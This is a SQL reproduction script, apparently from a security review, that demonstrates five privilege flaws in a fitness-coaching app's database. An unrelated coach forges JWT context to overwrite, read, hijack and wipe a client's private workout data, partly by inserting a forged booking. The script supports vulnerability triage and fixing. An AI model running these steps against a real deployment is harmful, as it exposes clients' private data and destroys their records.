
-- repro_714582a.sql
-- Reproduces Pecs Round 4 P0 vulnerabilities against commit 714582a / ae6fe12 on real_live_schema_v4.sql
\set ON_ERROR_STOP on

-- Helper to set JWT context
create or replace function pg_temp.as_user(p_uid uuid, p_role text default 'authenticated')
returns void language plpgsql as $$
begin
  perform set_config('request.jwt.claim.sub', coalesce(p_uid::text, ''), true);
  perform set_config('request.jwt.claim.role', p_role, true);
  perform set_config('request.jwt.claims', jsonb_build_object('sub', p_uid, 'role', p_role)::text, true);
end;
$$;

-- Seed identities (schema_v4 uses auth.users / profiles / trainers / clients / client_records)
do $$
declare
  v_owner   uuid := '00000000-0000-0000-0000-000000000001';
  v_coach_a uuid := '00000000-0000-0000-0000-000000000002';
  v_coach_b uuid := '00000000-0000-0000-0000-000000000003';
  v_client  uuid := '00000000-0000-0000-0000-000000000004';
  v_today   date := (now() at time zone 'America/Los_Angeles')::date;
  v_slot    int  := extract(hour from (now() at time zone 'America/Los_Angeles'))::int * 60
                  + extract(minute from (now() at time zone 'America/Los_Angeles'))::int;
  v_cnt     int;
  v_val     numeric;
  v_logs    jsonb;
  v_trainer uuid;
begin
  insert into auth.users (id) values (v_owner), (v_coach_a), (v_coach_b), (v_client);
  insert into public.profiles (id, role) values
    (v_owner, 'owner'), (v_coach_a, 'coach'), (v_coach_b, 'coach'), (v_client, 'client');
  insert into public.trainers (profile_id) values (v_owner), (v_coach_a), (v_coach_b);
  insert into public.clients (profile_id) values (v_client);
  insert into public.client_records (profile_id, data) values (v_client, '{}'::jsonb);

  -- Setup: Client logs a PRIVATE morning Watch workout (attempt-morning) and finishes it
  perform pg_temp.as_user(v_client);
  set local role authenticated;
  perform public.watch_upsert_own_set(
    v_today, 'day-1', 'prog-1', 'Bench Press', 1, 'weight', 225, now() - interval '2 hours', 'attempt-morning', null, false
  );
  perform public.watch_append_own_log(jsonb_build_object(
    'id', 'attempt-morning', 'date', v_today::text, 'dayId', 'day-1', 'programId', 'prog-1',
    'watchShared', true, 'loggedBy', 'client',
    'exercises', jsonb_build_array(jsonb_build_object(
      'name', 'Bench Press', 'sets', jsonb_build_array(jsonb_build_object('setNum', 1, 'weight', 225, 'weightAt', (now() - interval '2 hours')::text))
    ))
  ));

  -- ATTACK 1 (P0-1): Unrelated Coach B calls legacy upsert_live_set to overwrite Client's Watch-mirrored row
  perform pg_temp.as_user(v_coach_b);
  perform public.upsert_live_set(v_client, v_today, 'day-1', 'prog-1', 'Bench Press', 1, 'weight', 999, now());
  reset role;
  select weight into v_val from public.live_set_logs
   where client_id = v_client and log_date = v_today and day_id = 'day-1' and exercise_name = 'Bench Press' and set_num = 1;
  raise notice 'REPRO_P0_1_LEGACY_UPSERT: Coach B overwrote live_set_logs weight to % (expected vulnerability: 999)', v_val;

  -- ATTACK 2 (P0-2): Later same day, Coach B starts an evening walk-in run via start_live_day -> reads PRIVATE morning Watch sets!
  perform pg_temp.as_user(v_coach_b);
  set local role authenticated;
  perform public.start_live_day(v_client, v_today, 'day-1', 'prog-1', 'coach', v_coach_b);
  select count(*) into v_cnt from public.watch_live_sets where attempt_id = 'attempt-morning';
  raise notice 'REPRO_P0_2_MORNING_LEAK: Coach B sees % rows of Client private morning Watch attempt (expected vulnerability: >=1)', v_cnt;

  -- ATTACK 3 (P0-2b): Coach A takes over Coach B's active run via start_live_day!
  perform pg_temp.as_user(v_coach_a);
  perform public.start_live_day(v_client, v_today, 'day-1', 'prog-1', 'coach', v_coach_a);
  reset role;
  select trainer_id into v_trainer from public.live_day_runs where client_id = v_client and ended_at is null limit 1;
  raise notice 'REPRO_P0_2B_RUN_TAKEOVER: Active run trainer_id hijacked to % (Coach A = %)', v_trainer, v_coach_a;

  -- Close runs for Attack 4
  update public.live_day_runs set ended_at = now() where client_id = v_client;

  -- ATTACK 4 (P0-3a): Unrelated Coach B directly INSERTs a forged booking for Client right now -> reads private Watch sets!
  perform pg_temp.as_user(v_coach_b);
  set local role authenticated;
  insert into public.bookings (client_id, trainer_id, date, slot_min, session_type, duration_min)
  values (v_client, v_coach_b, v_today, greatest(0, v_slot - 5), '1on1', 60);
  select count(*) into v_cnt from public.watch_live_sets where attempt_id = 'attempt-morning';
  raise notice 'REPRO_P0_3A_FORGED_BOOKING: Coach B forged booking and sees % rows of private Watch attempt (expected vulnerability: >=1)', v_cnt;

  -- ATTACK 5 (P0-3c): Unrelated Coach B wipes Client Watch workout from client_records.workoutLogs via patch_client_record!
  perform public.patch_client_record(v_client, '{"workoutLogs": []}'::jsonb);
  reset role;
  select data->'workoutLogs' into v_logs from public.client_records where profile_id = v_client;
  raise notice 'REPRO_P0_3C_WHOLE_LIST_WIPE: client_records.workoutLogs after Coach B patch_client_record = % (expected vulnerability: [])', v_logs;
end $$;
